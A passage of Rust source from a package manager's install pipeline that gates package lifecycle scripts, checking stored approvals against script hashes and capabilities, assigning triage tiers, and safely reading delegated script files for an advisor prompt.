    /// warm-index pass to have neither install-phase scripts nor `binding.gyp`.
    pub scriptless_pkg_dirs: Option<&'a HashSet<PathBuf>>,
    /// Borrowed v2 store handle queried directly for verified scriptless
    /// package dirs without cloning the store-wide `HashSet<PathBuf>`.
    pub scriptless_store: Option<&'a lpm_store::v2::Store>,
    /// When true, trusted scripted packages that were not excluded by
    /// `execution_exclusions` are recorded in `pending_trusted_packages` so a
    /// subsequent `--auto-build` run knows there are unbuilt trusted scripts.
    pub record_unbuilt_trusted: bool,
}

enum ScriptCaptureOutcome {
    Blocked(Box<BlockedPackage>),
    TrustedUnbuilt(PendingTrustedPackage),
}

fn compute_blocked_and_pending_trusted(
    project_dir: &Path,
    installed: &[BlockedCapturePackage],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    extras: BlockedSetCaptureOptions<'_>,
) -> Result<(Vec<BlockedPackage>, Vec<PendingTrustedPackage>), LpmError> {
    use rayon::prelude::*;

    // Capture the active workspace materialization coordinator before crossing
    // into rayon worker threads where Tokio task-locals are unavailable.
    let workspace_materialization = crate::commands::install::workspace_materialization::current();
    let record_unbuilt_trusted = extras.record_unbuilt_trusted;
    let runtime_abi = crate::commands::rebuild::ProjectRuntimeAbiCache::new(project_dir);

    let per_pkg =
        |package: &BlockedCapturePackage| -> Result<Option<ScriptCaptureOutcome>, LpmError> {
            let BlockedCapturePackage {
                name,
                version,
                integrity,
                package_dir: pkg_dir,
                ..
            } = package;
            if policy.is_build_denied(name, version) {
                return Ok(None);
            }
            if let Some(set) = extras.execution_exclusions
                && set.contains(&(
                    name.clone(),
                    version.clone(),
                    integrity.clone(),
                    package.instance_id,
                ))
            {
                return Ok(None);
            }
            if extras
                .scriptless_pkg_dirs
                .is_some_and(|set| set.contains(pkg_dir))
                || extras
                    .scriptless_store
                    .is_some_and(|store| store.is_verified_scriptless_pkg_dir(pkg_dir))
            {
                return Ok(None);
            }
            let Some(script_data) = (match workspace_materialization.as_deref() {
                Some(coordinator) => coordinator.cached_script_hash_with_phase_bodies(pkg_dir)?,
                None => {
                    lpm_security::script_hash::try_compute_script_hash_with_phase_bodies(pkg_dir)?
                }
            }) else {
                return Ok(None);
            };
            let script_hash = script_data.hash;
            let phase_bodies = script_data.phase_bodies;
            if let Some(set) = extras.advisor_approvals
                && set.contains(&(
                    name.clone(),
                    version.clone(),
                    integrity.clone(),
                    script_hash.clone(),
                ))
            {
                return Ok(None);
            }
            let phases_present: Vec<String> = phase_bodies.iter().map(|(n, _)| n.clone()).collect();

            // Identity context affects the displayed tier only. Execution and advisor
            // collection still require review of recognized delegated files.
            let repository = read_manifest_repository(pkg_dir);
            let ctx = lpm_security::static_gate::ManifestContext {
                package_name: name.as_str(),
                repository: repository.as_deref(),
                bin_names: &[],
                publish_age_secs: None,
                min_release_age_secs: 0,
            };
            let static_tier: Option<lpm_security::triage::StaticTier> = phase_bodies
                .iter()
                .map(|(_, body)| lpm_security::static_gate::classify_with_context(body, Some(&ctx)))
                .reduce(lpm_security::triage::StaticTier::worse_of);

            // Strict gate query. binds approvals to
            // (name, version, integrity, script_hash).
            let trust = policy.can_run_scripts_strict(
                name,
                version,
                integrity.as_deref(),
                Some(&script_hash),
            );

            let (is_blocked, binding_drift) = match trust {
                // Strict approval covers this exact tuple — NOT blocked
                // by the script-hash gate — but also consult the capability gate.
                // A Strict-matched package with a widened capability
                // request that the stored binding doesn't cover must
                // still be blocked so approve-scripts can surface it.
                // Without this, install-time capture would silently
                // omit such packages, and `lpm rebuild` would skip them
                // with CapabilityNotApproved downstream — no remediation
                // path for the user.
                TrustMatch::Strict => {
                    let binding = policy.trusted_dependencies.binding_for_artifact(
                        name,
                        version,
                        integrity.as_deref(),
                        Some(&script_hash),
                    );
                    if requested_capabilities
                        .requires_review_despite_strict_match(user_bound, binding)
                    {
                        // `binding_drift = true` so approve-scripts's
                        // existing "previously approved, please re-review"
                        // wording fires. This is the user-accurate
                        // framing for a capability-mismatch: the
                        // previous approval exists but doesn't cover
                        // the current request.
                        (true, true)
                    } else {
                        (false, false)
                    }
                }
                // Legacy bare-name entry covers it leniently — NOT blocked
                // (the existing build pipeline will run the script with a
                // deprecation warning). Legacy entries have no binding to check the capability
                // hash against; the helper returns true for any widening
                // request against a Legacy match. That's correct — a
                // bare-name approval cannot cover a widening capability
                // request, and surfacing such packages in the blocked set
                // lets the user upgrade to a rich capability-hash-bearing
                // approval via `lpm approve-scripts`.
                TrustMatch::LegacyNameOnly => {
                    if requested_capabilities.requires_review_despite_strict_match(user_bound, None)
                    {
                        (true, false)
                    } else {
                        (false, false)
                    }
                }
                // Rich entry exists but the binding doesn't match — BLOCKED
                // and flagged as drift so approve-scripts can show a special
                // "previously approved, please re-review" message.
                TrustMatch::BindingDrift { .. } => (true, true),
                // No matching entry at all — BLOCKED, first-time review.
                TrustMatch::NotTrusted => (true, false),
            };

            if !is_blocked {
                if record_unbuilt_trusted {
                    let scripts_map: std::collections::HashMap<String, String> =
                        phase_bodies.iter().cloned().collect();
                    if !crate::commands::rebuild::package_has_valid_build_marker(
                        pkg_dir,
                        name,
                        &scripts_map,
                        &script_hash,
                        &runtime_abi,
                    ) {
                        return Ok(Some(ScriptCaptureOutcome::TrustedUnbuilt(
                            PendingTrustedPackage {
                                name: name.clone(),
                                version: version.clone(),
                            },
                        )));
                    }
                }
                return Ok(None);
            }

            // metadata forwarding. The caller (install.rs)
            // populates `metadata` from the same registry responses
            // the cooldown check already fetched, so this is a
            // memory-only hash-map lookup per package.
            let entry = metadata.get(name, version, integrity.as_deref());
            Ok(Some(ScriptCaptureOutcome::Blocked(Box::new(
                BlockedPackage {
                    name: name.clone(),
                    version: version.clone(),
                    integrity: integrity.clone(),
                    script_hash: Some(script_hash),
                    phases_present,
                    binding_drift,
                    // populates `static_tier` from the
                    // worst-wins reduction above.
                    static_tier,
                    reach: Some(crate::commands::rebuild::script_reach(
                        pkg_dir,
                        &phase_bodies,
                        extras.registry_packages,
                    )),
                    // forwarded from the install
                    // pipeline's per-package provenance fetch. Populated
                    // for EVERY blocked package that went through the
                    // drift gate, not just those whose drift fired —
                    // prevents the previous "hardcoded None" underfill
                    // and closes the approve-scripts
                    // write-path (binding.provenance_at_approval is
                    // written from this value on approval).
                    provenance_at_capture: entry.and_then(|e| e.provenance_at_capture.clone()),
                    published_at: entry.and_then(|e| e.published_at.clone()),
                    behavioral_tags_hash: entry.and_then(|e| e.behavioral_tags_hash.clone()),
                    behavioral_tags: entry.and_then(|e| e.behavioral_tags.clone()),
                },
            ))))
        };

    let walk_start = std::time::Instant::now();
    // Skip parallel Rayon dispatch when few unverified manifests remain to read.
    const PARALLEL_BLOCKED_SCAN_THRESHOLD: usize = 512;
    let use_parallel = installed.len() >= PARALLEL_BLOCKED_SCAN_THRESHOLD
        && if extras.scriptless_pkg_dirs.is_some() || extras.scriptless_store.is_some() {
            installed
                .iter()
                .filter(|pkg| {
                    !extras
                        .scriptless_pkg_dirs
                        .is_some_and(|set| set.contains(&pkg.package_dir))
                        && !extras.scriptless_store.is_some_and(|store| {
                            store.is_verified_scriptless_pkg_dir(&pkg.package_dir)
                        })
                })
                .take(PARALLEL_BLOCKED_SCAN_THRESHOLD)
                .count()
                >= PARALLEL_BLOCKED_SCAN_THRESHOLD
        } else {
            true
        };
    let rows: Result<Vec<_>, LpmError> = if use_parallel {
        installed.par_iter().map(per_pkg).collect()
    } else {
        installed.iter().map(per_pkg).collect()
    };
    let mut blocked: Vec<BlockedPackage> = Vec::new();
    let mut pending_trusted: Vec<PendingTrustedPackage> = Vec::new();
    for outcome in rows?.into_iter().flatten() {
        match outcome {
            ScriptCaptureOutcome::Blocked(pkg) => blocked.push(*pkg),
            ScriptCaptureOutcome::TrustedUnbuilt(pkg) => pending_trusted.push(pkg),
        }
    }
    tracing::debug!(
        "perf.post_install_walk pkgs={} ms={}",
        installed.len(),
        walk_start.elapsed().as_millis()
    );

    normalize_blocked_packages(&mut blocked);
    pending_trusted.sort();
    pending_trusted.dedup();
    Ok((blocked, pending_trusted))
}

#[cfg(any(test, feature = "test-support"))]
fn compute_blocked_packages_with_metadata_and_baseline(
    installed: &[BlockedCapturePackage],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    extras: BlockedSetCaptureOptions<'_>,
) -> Result<Vec<BlockedPackage>, LpmError> {
    compute_blocked_and_pending_trusted(
        Path::new("."),
        installed,
        policy,
        metadata,
        requested_capabilities,
        user_bound,
        extras,
    )
    .map(|(blocked, _)| blocked)
}

/// Combine equivalent approvals without weakening their review requirements.
pub fn normalize_blocked_packages(packages: &mut Vec<BlockedPackage>) {
    packages.sort_by(|a, b| {
        (&a.name, &a.version, &a.integrity, &a.script_hash).cmp(&(
            &b.name,
            &b.version,
            &b.integrity,
            &b.script_hash,
        ))
    });
    packages.dedup_by(|next, prior| {
        if (
            &next.name,
            &next.version,
            &next.integrity,
            &next.script_hash,
        ) != (
            &prior.name,
            &prior.version,
            &prior.integrity,
            &prior.script_hash,
        ) {
            return false;
        }
        prior.static_tier = match (prior.static_tier, next.static_tier) {
            (Some(a), Some(b)) => Some(a.worse_of(b)),
            _ => None,
        };
        prior.reach = match (prior.reach.take(), next.reach.as_ref()) {
            (Some(a), Some(b)) => Some(a.merged(b)),
            _ => None,
        };
        prior.binding_drift |= next.binding_drift;
        prior
            .phases_present
            .extend(next.phases_present.iter().cloned());
        prior.phases_present.sort_by(|a, b| {
            let rank = |phase: &str| {
                lpm_security::EXECUTED_INSTALL_PHASES
                    .iter()
                    .position(|value| *value == phase)
            };
            (rank(a), a).cmp(&(rank(b), b))
        });
        prior.phases_present.dedup();
        if prior.published_at != next.published_at {
            prior.published_at = None;
        }
        if prior.behavioral_tags_hash != next.behavioral_tags_hash
            || prior.behavioral_tags != next.behavioral_tags
        {
            prior.behavioral_tags_hash = None;
            prior.behavioral_tags = None;
        }
        if prior.provenance_at_capture != next.provenance_at_capture {
            prior.provenance_at_capture = None;
        }
        true
    });
}

#[cfg(any(test, feature = "test-support"))]
pub fn resolve_blocked_package_dir(
    store: &PackageStore,
    name: &str,
    version: &str,
    baseline_index: Option<&lpm_store::V2BaselineIndex>,
) -> PathBuf {
    baseline_index
        .and_then(|index| index.lookup(name, version))
        .map_or_else(
            || store.package_dir(name, version),
            |baseline| baseline.package_dir.clone(),
        )
}

/// The end-to-end install hook: compute → compare to previous → write →
/// return whether to emit a banner.
///
/// Thin wrapper over [`capture_blocked_set_after_install_with_metadata`]
/// that supplies an empty metadata map + baseline capability
/// defaults.
///
/// All production install paths call `_with_metadata` directly with the project's
/// real `CapabilitySet` + `UserBound` so capture + enforcement
/// cannot diverge. This wrapper is retained solely as the stable
/// test-facing signature; tests that don't exercise the capability
/// gate pass through it to avoid constructing capability defaults
/// by hand.
#[cfg(any(test, feature = "test-support"))]
pub fn capture_blocked_set_after_install(
    project_dir: &Path,
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    policy: &SecurityPolicy,
) -> Result<BlockedSetCapture, LpmError> {
    // Baseline capability defaults: see the matching comment on
    // [`compute_blocked_packages`]. Post-6d-follow-up this
    // wrapper has no production callers — both install entry
    // points (online at install.rs `run_with_options`, offline /
    // fast-path at install.rs `run_link_and_finish`) call
    // `_with_metadata` directly with the project's real
    // capability inputs. This wrapper is retained as the stable
    // test-facing signature so existing tests don't need to
    // construct capability defaults manually.
    capture_blocked_set_after_install_with_metadata(
        project_dir,
        store,
        installed,
        policy,
        &BlockedSetMetadata::default(),
        &crate::capability::CapabilitySet::default(),
        &crate::capability::UserBound::default(),
        None,
        lpm_store::StoreVersion::from_env(),
    )
}

/// metadata-aware variant of
/// [`capture_blocked_set_after_install`]. Used by the install pipeline
/// where per-package metadata is available; see [`BlockedSetMetadata`].
#[allow(clippy::too_many_arguments)]
#[cfg(any(test, feature = "test-support"))]
pub fn capture_blocked_set_after_install_with_metadata(
    project_dir: &Path,
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    // threaded through to
    // `compute_blocked_packages_with_metadata` so install-time
    // capture catches capability-widened packages that strict-
    // match on script-hash.
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    // see `compute_blocked_packages_with_metadata`.
    // When `Some`, matching triples are removed from the persisted
    // blocked set before fingerprint + write so post-install JSON
    // + the "remain blocked after auto-build" pointer don't report
    // stale state for packages whose scripts already executed via
    // the AdvisorApprovedThisRun trust path. The install caller
    // gates this on `auto_build_attempted` (via
    // `select_approvals_for_capture`); when auto-build won't fire,
    // it passes `None` so approved-but-not-run packages remain
    // visible to `lpm approve-scripts` after the session drops.
    advisor_approvals: Option<
        &std::collections::HashSet<crate::triage_advisor_session::AdvisorApprovalKey>,
    >,
    store_version: lpm_store::StoreVersion,
) -> Result<BlockedSetCapture, LpmError> {
    capture_blocked_set_after_install_with_metadata_and_exclusions(
        project_dir,
        store,
        installed,
        policy,
        metadata,
        requested_capabilities,
        user_bound,
        advisor_approvals,
        None,
        store_version,
    )
}

#[allow(clippy::too_many_arguments)]
#[cfg(any(test, feature = "test-support"))]
pub fn capture_blocked_set_after_install_with_metadata_and_exclusions(
    project_dir: &Path,
    store: &PackageStore,
    installed: &[(String, String, Option<String>)],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    advisor_approvals: Option<
        &std::collections::HashSet<crate::triage_advisor_session::AdvisorApprovalKey>,
    >,
    execution_exclusions: Option<&HashSet<crate::commands::rebuild::RebuildPackageIdentity>>,
    store_version: lpm_store::StoreVersion,
) -> Result<BlockedSetCapture, LpmError> {
    let baseline_index = if store_version.uses_virtual_store() {
        Some(lpm_store::V2BaselineIndex::for_project(
            project_dir,
            &store.lpm_root()?,
        ))
    } else {
        None
    };

    capture_blocked_set_after_install_with_options(
        project_dir,
        &test_capture_packages(store, installed, baseline_index.as_ref()),
        policy,
        metadata,
        requested_capabilities,
        user_bound,
        BlockedSetCaptureOptions {
            advisor_approvals,
            execution_exclusions,
            registry_packages: None,
            scriptless_pkg_dirs: None,
            scriptless_store: None,
            record_unbuilt_trusted: false,
        },
    )
}

#[allow(clippy::too_many_arguments)]
pub fn capture_blocked_set_after_install_with_options(
    project_dir: &Path,
    installed: &[BlockedCapturePackage],
    policy: &SecurityPolicy,
    metadata: &BlockedSetMetadata,
    requested_capabilities: &crate::capability::CapabilitySet,
    user_bound: &crate::capability::UserBound,
    options: BlockedSetCaptureOptions<'_>,
) -> Result<BlockedSetCapture, LpmError> {
    let (blocked, pending_trusted_packages) = compute_blocked_and_pending_trusted(
        project_dir,
        installed,
        policy,
        metadata,
        requested_capabilities,
        user_bound,
        options,
    )?;
    let fingerprint = compute_blocked_set_fingerprint(&blocked);

    let previous = read_build_state(project_dir);
    let previous_fingerprint = previous.as_ref().map(|p| p.blocked_set_fingerprint.clone());
    let previous_was_non_empty = previous
        .as_ref()
        .is_some_and(|p| !p.blocked_packages.is_empty());

    let fingerprint_changed = previous_fingerprint
        .as_deref()
        .is_none_or(|prev| prev != fingerprint); // no previous state → "changed" from None

    let now_empty = blocked.is_empty();

    // Decide emission:
    let (should_emit_warning, all_clear_banner) = if fingerprint_changed {
        if now_empty && previous_was_non_empty {
            // Positive case: previously had blocked entries, all now approved.
            (true, true)
        } else if now_empty {
            // First install ever AND nothing to block. Silent.
            (false, false)
        } else {
            // First install with blocks, OR new package added, OR script
            // hash drifted. Loud.
            (true, false)
        }
    } else {
        // Fingerprint unchanged: silent regardless of count.
        (false, false)
    };

    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: fingerprint,
        captured_at: current_rfc3339(),
        blocked_packages: blocked,
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages,
    };

    write_build_state_if_changed(project_dir, &state, previous.as_ref())?;

    Ok(BlockedSetCapture {
        state,
        previous_fingerprint,
        should_emit_warning,
        all_clear_banner,
    })
}

/// Path helper. Centralized so any future relocation only changes one site.
pub fn build_state_path(project_dir: &Path) -> PathBuf {
    project_dir.join(".lpm").join(BUILD_STATE_FILENAME)
}

/// Read the package.json from `<store>/<safe_name>@<version>/` and
/// return the `(phase_name, body)` pairs for each entry in
/// [`lpm_security::EXECUTED_INSTALL_PHASES`] that is present and has
/// a non-empty body.
///
/// Replaces the earlier `read_present_install_phases` (names-only)
/// variant. The one caller — `compute_blocked_packages_with_metadata`
/// — needs the bodies in to run the static-gate classifier
/// alongside the existing `phases_present` derivation, and folding the
/// two into one pass over the JSON avoids reading / re-parsing
/// `package.json` twice per blocked candidate.
///
/// A package that names no `install` script but gets a native build
/// anyway has that build as its `install` body (see
/// [`lpm_security::native_build::implied_install_script`]).
///
/// Returns an empty vec on any of:
/// - missing `package.json` (store miss — the gate already fails
///   closed elsewhere),
/// - malformed JSON,
/// - a non-object `scripts` field,
/// - no present install phases with non-empty bodies.
///
/// Output order matches [`lpm_security::EXECUTED_INSTALL_PHASES`]
/// (`preinstall`, `install`, `postinstall`), NOT the order of keys in
/// the source JSON — matching the script-hash invariant so downstream
/// aggregation is stable across re-serializations of `package.json`.
///
/// exposed as `pub` so the version-diff renderer can
/// read both the prior and candidate phase bodies out of the store
/// for unified-diff rendering. Callers outside this module must not
/// assume a body is present in the store — the prior version may
/// have been evicted by `lpm cache clean` or a fresh clone.
pub fn read_install_phase_bodies(pkg_dir: &Path) -> Vec<(String, String)> {
    #[derive(serde::Deserialize)]
    struct InstallPhaseManifest {
        #[serde(default)]
        scripts: Option<serde_json::Value>,
        #[serde(default)]
        gypfile: Option<bool>,
    }

    let pkg_json_path = pkg_dir.join("package.json");
    let Ok(content) =
        lpm_common::read_text_file_capped(&pkg_json_path, lpm_common::CONFIG_FILE_SIZE_CAP_BYTES)
    else {
        return vec![];
    };
    let trimmed = lpm_common::strip_utf8_bom_str(&content);
    let raw = trimmed.as_bytes();
    let has_install_needle = raw.windows(7).any(|w| w == b"install") || raw.contains(&b'\\');
    let has_gyp = lpm_security::native_build::has_binding_gyp(pkg_dir);
    if !has_install_needle && !has_gyp {
        return vec![];
    }
    let Ok(manifest) = serde_json::from_str::<InstallPhaseManifest>(trimmed) else {
        return vec![];
    };
    let scripts = match manifest.scripts.as_ref() {
        Some(scripts) => match scripts.as_object() {
            Some(scripts) => Some(scripts),
            None => return vec![],
        },
        None => None,
    };
    let implied_install = (has_gyp
        && lpm_security::native_build::scripts_leave_install_to_binding_gyp(
            scripts
                .and_then(|s| s.get("install"))
                .and_then(serde_json::Value::as_str),
            scripts
                .and_then(|s| s.get("preinstall"))
                .and_then(serde_json::Value::as_str),
            manifest.gypfile,
        ))
    .then_some(lpm_security::native_build::IMPLIED_INSTALL_SCRIPT);

    lpm_security::EXECUTED_INSTALL_PHASES
        .iter()
        .filter_map(|phase| {
            scripts
                .and_then(|scripts| scripts.get(*phase))
                .and_then(|v| v.as_str())
                .filter(|s| !s.is_empty())
                .or(implied_install.filter(|_| *phase == "install"))
                .map(|s| ((*phase).to_string(), s.to_string()))
        })
        .collect()
}

/// Extract the `repository` URL from a package's `package.json` at
/// the given store directory.
///
/// Accepts both manifest shapes:
/// - String form: `"repository": "github.com/lovell/sharp"`
/// - Object form: `"repository": { "type": "git", "url": "git+https://github.com/lovell/sharp.git" }`
///
/// Returns the URL as-is when present and non-empty; the advisor's
/// prompt does the host-recognition. Returns `None` if the manifest
/// is missing, unparseable, or doesn't carry the field. **Pure**:
/// reads disk but writes nothing.
pub fn read_manifest_repository(pkg_dir: &Path) -> Option<String> {
    let pkg_json_path = pkg_dir.join("package.json");
    let content =
        lpm_common::read_text_file_capped(&pkg_json_path, lpm_common::CONFIG_FILE_SIZE_CAP_BYTES)
            .ok()?;
    let parsed: serde_json::Value = serde_json::from_str(&content).ok()?;
    let repo = parsed.get("repository")?;
    match repo {
        serde_json::Value::String(s) if !s.is_empty() => Some(s.clone()),
        serde_json::Value::Object(obj) => obj
            .get("url")
            .and_then(|v| v.as_str())
            .filter(|s| !s.is_empty())
            .map(|s| s.to_string()),
        _ => None,
    }
}

/// Maximum bytes of a referenced script's content embedded in the
/// advisor prompt. 32 KB matches the runbook
/// cap. Files larger than this are truncated mid-line and the
/// embedded view ends with a `\n... [truncated for prompt context]\n`
/// marker so the model knows the slice is partial.
pub const REFERENCED_SCRIPT_MAX_BYTES: usize = 32 * 1024;

/// Bytes read past [`REFERENCED_SCRIPT_MAX_BYTES`]: enough to decode the
/// character that straddles the cap and to know the file goes on.
const REFERENCED_SCRIPT_READ_AHEAD: usize = 8;

/// Embeddable file content for the advisor prompt. The runbook caps
/// depth at 1 (no recursive require
/// following) and scope to explicit safe-relative paths.
pub struct ReferencedScriptCap {
    pub filename: String,
    pub content: String,
}

/// Scan a script body for files it delegates to, then read each from
/// the package's store directory with the
/// caps the runbook prescribes:
///
/// - **Depth = 1.** Only the file the body names directly is
///   embedded. A second-level `require` chain stays inside that
///   file's content; if the advisor wants to see it, the user must
///   approve manually.
/// - **Size ≤ 32 KB per file.** Larger files are truncated mid-line
///   with an explicit `... [truncated for prompt context]` marker.
/// - **Path = explicit safe-relative only.** Paths that escape the
///   package root (`..`, absolute, `~`, `$VAR`) are rejected — the
///   script body's escape attempt is itself suspicious; let the
///   advisor see the body without an unsafe embedded view.
/// - **Non-text content rejected.** Binary files (detected by NUL
///   bytes in the first 4 KB) are NOT embedded; the prompt's
///   "delegate-to-binary" suspicion handling kicks in.
///
/// Returns the list of `(filename, content)` pairs for each
/// successfully-read delegate. An empty result means the body
/// doesn't delegate, OR every candidate file was rejected by a cap.
/// Both cases route to the no-embedded-view advisor path.
pub fn collect_referenced_scripts(pkg_dir: &Path, script_body: &str) -> Vec<(String, String)> {
    let candidates = parse_delegated_paths(script_body);
    let mut out = Vec::with_capacity(candidates.len());
    for path in candidates {
        let Some(content) = read_referenced_file(pkg_dir, &path) else {
            continue;
        };
        out.push((path, content));
    }
    out
}

/// Extract relative paths the script body delegates to. Dispatches
/// through [`lpm_security::static_gate::extract_delegate_path`] — the
/// shared parser used by both the script-hash binding and the static
/// gate's own classifier branches. Anything fancier than `node
/// <safe-relative-path>.{js,cjs,mjs}` returns an empty list; the
/// advisor sees the body without an embedded view.
fn parse_delegated_paths(script_body: &str) -> Vec<String> {
    lpm_security::static_gate::extract_delegate_path(script_body)
        .into_iter()
        .collect()
}

/// Read one referenced file from the package directory with the
/// referenced-script caps. Returns `None` for missing files, path-escape
/// attempts (defense in depth — the safe-relative check above
/// should catch these but a sym-linked package root could still
/// surprise us), non-text files (detected by NUL bytes in the head),
/// or read errors. Otherwise returns the file content, truncated at
/// `REFERENCED_SCRIPT_MAX_BYTES` with the explicit marker.
fn read_referenced_file(pkg_dir: &Path, rel_path: &str) -> Option<String> {
    // Defense-in-depth canonical-prefix check: build the absolute
    // path, canonicalize both ends, and confirm the resolved file
    // sits inside `pkg_dir`. This catches sym-link traversals the
    // raw-string `is_safe_relative_path` predicate doesn't see.
    let candidate = pkg_dir.join(rel_path);
    let canonical_root = std::fs::canonicalize(pkg_dir).ok()?;
    let canonical_target = std::fs::canonicalize(&candidate).ok()?;
    if !canonical_target.starts_with(&canonical_root) {
        return None;
    }

    // Decoding looks at most four bytes past a character's start, so the
    // cap and a few more bytes decode the embedded prefix exactly, and any
    // bytes beyond them mean the file is longer than the cap.
    let bytes = lpm_common::read_file_prefix(
        &canonical_target,
        (REFERENCED_SCRIPT_MAX_BYTES + REFERENCED_SCRIPT_READ_AHEAD) as u64,
    )
    .ok()?;

    // Binary detection: any NUL byte in the first 4 KB pushes the
    // file out of the embed path. Most JavaScript / shell scripts
    // are pure text; a NUL byte is either a compiled binary, a
    // bundled binary blob, or an obfuscation attempt — none of
    // which we want to dump verbatim into a prompt.
    let head = &bytes[..bytes.len().min(4 * 1024)];
    if head.contains(&0u8) {
        return None;
    }

    // UTF-8 conversion is lossy on purpose: the advisor reads the
    // body as untrusted text, so a stray non-UTF-8 byte gets
    // replaced with U+FFFD rather than failing the embed entirely.
    let mut content = String::from_utf8_lossy(&bytes).into_owned();
    if content.len() > REFERENCED_SCRIPT_MAX_BYTES {
        // Truncate at the cap. Walk backward to a char boundary so
        // we don't split a multi-byte sequence (which would render
        // as U+FFFD in the prompt).
        let mut cut = REFERENCED_SCRIPT_MAX_BYTES;
        while cut > 0 && !content.is_char_boundary(cut) {
            cut -= 1;
        }
        content.truncate(cut);
        content.push_str("\n... [truncated for prompt context]\n");
    }
    Some(content)
}

/// — per-tier counts for a blocked set.
///
/// Returns `(green, amber, red)` with these accounting rules:
/// - `Some(Green)` → green.
/// - `Some(Red)` → red.
/// - `Some(Amber)` / `Some(AmberLlm)` / `None` → amber. The two
///   amber variants collapse because they're indistinguishable to
///   the user's "needs review" mental model — `AmberLlm` just means
///   an LLM weighed in. `None` means persisted state predates the
///   triage gate; conservative: count unknowns as amber so the
///   user's eye is drawn to them.
///
/// Exposed so a future `--json` install shape and the human
/// summary line share one counting function.
pub fn count_blocked_by_tier(blocked: &[BlockedPackage]) -> (usize, usize, usize) {
    use lpm_security::triage::StaticTier;
    let mut green = 0usize;
    let mut amber = 0usize;
    let mut red = 0usize;
    for bp in blocked {
        match bp.static_tier {
            Some(StaticTier::Green) => green += 1,
            Some(StaticTier::Red) => red += 1,
            Some(StaticTier::Amber | StaticTier::AmberLlm) | None => amber += 1,
        }
    }
    (green, amber, red)
}

/// — triage-mode install summary line.
///
/// Rendered ONLY when `script-policy = "triage"` is the effective
/// policy. Replaces the multi-line
/// [`crate::commands::rebuild::show_install_build_hint`] output under
/// triage; `deny` / `allow` keep the existing hint untouched.
///
/// **Format (stable-onward; snapshot-tested):**
/// ```text
/// script-policy: triage (N green / M amber / K red → lpm approve-scripts)
/// ```
///
/// Agents parsing the line can substring-match the stable anchor
/// `"script-policy: triage ("` and the suffix
/// `" → lpm approve-scripts)"`. Counts are derived from
/// [`count_blocked_by_tier`] so any future JSON / machine-readable
/// output shares the same arithmetic.
pub fn format_triage_summary_line(blocked: &[BlockedPackage]) -> String {
    let (green, amber, red) = count_blocked_by_tier(blocked);
    format!(
        "script-policy: triage ({green} green / {amber} amber / {red} red → lpm approve-scripts)"
    )
}

fn current_rfc3339() -> String {
    lpm_common::Timestamp::now().to_rfc3339()
}

fn hex_lower(bytes: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut out = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0f) as usize] as char);
    }
    out
}

pub fn build_instance_baselines(
    project_dir: &Path,
    index: &lpm_store::V2BaselineIndex,
    lockfile: &lpm_lockfile::Lockfile,
) -> std::collections::HashMap<
    lpm_common::PackageInstanceId,
    std::sync::Arc<lpm_store::InstalledPackageBaseline>,
> {
    if index.is_flat_hoisted() {
        return build_all_instance_baselines(project_dir, index, lockfile)
            .into_iter()
            .filter_map(|(id, mut list)| list.drain(..).next().map(|first| (id, first)))
            .collect();
    }
    let locked_by_instance: std::collections::HashMap<_, _> = lockfile
        .packages
        .iter()
        .filter_map(|package| package.instance_id.map(|id| (id, package)))
        .collect();
    let mut to_visit = std::collections::VecDeque::new();
    for (local_name, resolution) in &lockfile.root_resolutions {
        let Some(instance_id) = resolution.instance_id else {
            continue;
        };
        let package_path = project_dir.join("node_modules").join(local_name);
        let Some(graph_digest) = index.graph_digest_for_package_dir(&package_path) else {
            continue;
        };
        to_visit.push_back((instance_id, graph_digest.to_string()));
    }

    let mut by_instance = std::collections::HashMap::with_capacity(locked_by_instance.len());
    let mut visited = HashSet::new();
    while let Some((instance_id, graph_digest)) = to_visit.pop_front() {
        if !visited.insert((instance_id, graph_digest.clone())) {
            continue;
        }
        let Some(package) = locked_by_instance.get(&instance_id) else {
            continue;
        };
        let Some(baseline) = index.lookup_shared_by_graph_digest(&graph_digest) else {
            continue;
        };
        if package
            .integrity
            .as_deref()
            .is_some_and(|integrity| integrity != baseline.integrity)
        {
            continue;
        }
        by_instance
            .entry(instance_id)
            .or_insert_with(|| std::sync::Arc::clone(baseline));

        let Some(dependencies) = index.graph_dependencies(&graph_digest) else {
            continue;
        };
        for dependency in dependencies {
            let target_id = package
                .dependency_targets
                .get(&dependency.local)
                .or_else(|| package.peer_targets.get(&dependency.local));
            let Some(target_id) = target_id.copied() else {
                continue;
            };
            let Some(target) = locked_by_instance.get(&target_id) else {
                continue;
            };
            if target.name == dependency.target_name && target.version == dependency.target_version
            {
                to_visit.push_back((target_id, dependency.target_graph_key.clone()));
            }
        }
    }
    by_instance
}

/// Return EVERY physical baseline copy per locked package instance.
///
/// Under virtual-store layouts each instance maps to one link entry; under
/// flat `--linker=hoisted`, a single instance may be materialized into
/// multiple nested `node_modules` directories and lifecycle scripts/patches
/// must run on every copy.
pub fn build_all_instance_baselines(
    project_dir: &Path,
    index: &lpm_store::V2BaselineIndex,
    lockfile: &lpm_lockfile::Lockfile,
) -> std::collections::HashMap<
    lpm_common::PackageInstanceId,
    Vec<std::sync::Arc<lpm_store::InstalledPackageBaseline>>,
> {
    if !index.is_flat_hoisted() {
        return build_instance_baselines(project_dir, index, lockfile)
            .into_iter()
            .map(|(id, baseline)| (id, vec![baseline]))
            .collect();
    }
    let mut by_instance: std::collections::HashMap<
        lpm_common::PackageInstanceId,
        Vec<std::sync::Arc<lpm_store::InstalledPackageBaseline>>,
    > = std::collections::HashMap::with_capacity(lockfile.packages.len());
    for package in &lockfile.packages {
